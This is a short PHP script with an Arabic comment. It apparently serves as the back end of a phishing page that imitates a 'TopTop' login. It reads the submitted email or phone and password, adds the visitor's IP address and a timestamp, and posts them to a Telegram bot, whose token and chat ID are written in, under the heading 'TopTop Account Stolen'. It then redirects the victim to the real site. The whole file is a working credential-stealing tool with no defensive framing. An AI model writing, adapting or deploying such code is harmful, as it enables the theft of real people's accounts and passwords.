<?php
// غيّر هنا بالتوكن وCHAT_ID اللي عندك
$TOKEN = "8032161263:AAFt7XQpqRuLQ2-1vjaYDJjv-rkvbSTV5Dc";
$CHAT_ID = "5729218031";

$email = $_POST['email'];
$pass = $_POST['pass'];
$ip = $_SERVER['REMOTE_ADDR'];
$time = date('Y-m-d H:i:s');

$message = "
🎰 TopTop Account Stolen 🎰
Email/Phone: $email
Password: $pass
IP: $ip
Time: $time
Page: Custom Shadow Page
";

$url = "https://api.telegram.org/bot$TOKEN/sendMessage";
$data = [
    'chat_id' => $CHAT_ID,
    'text' => $message,
    'parse_mode' => 'HTML'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $data);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_exec($ch);
curl_close($ch);

header("Location: https://toptop.com");
exit();
?>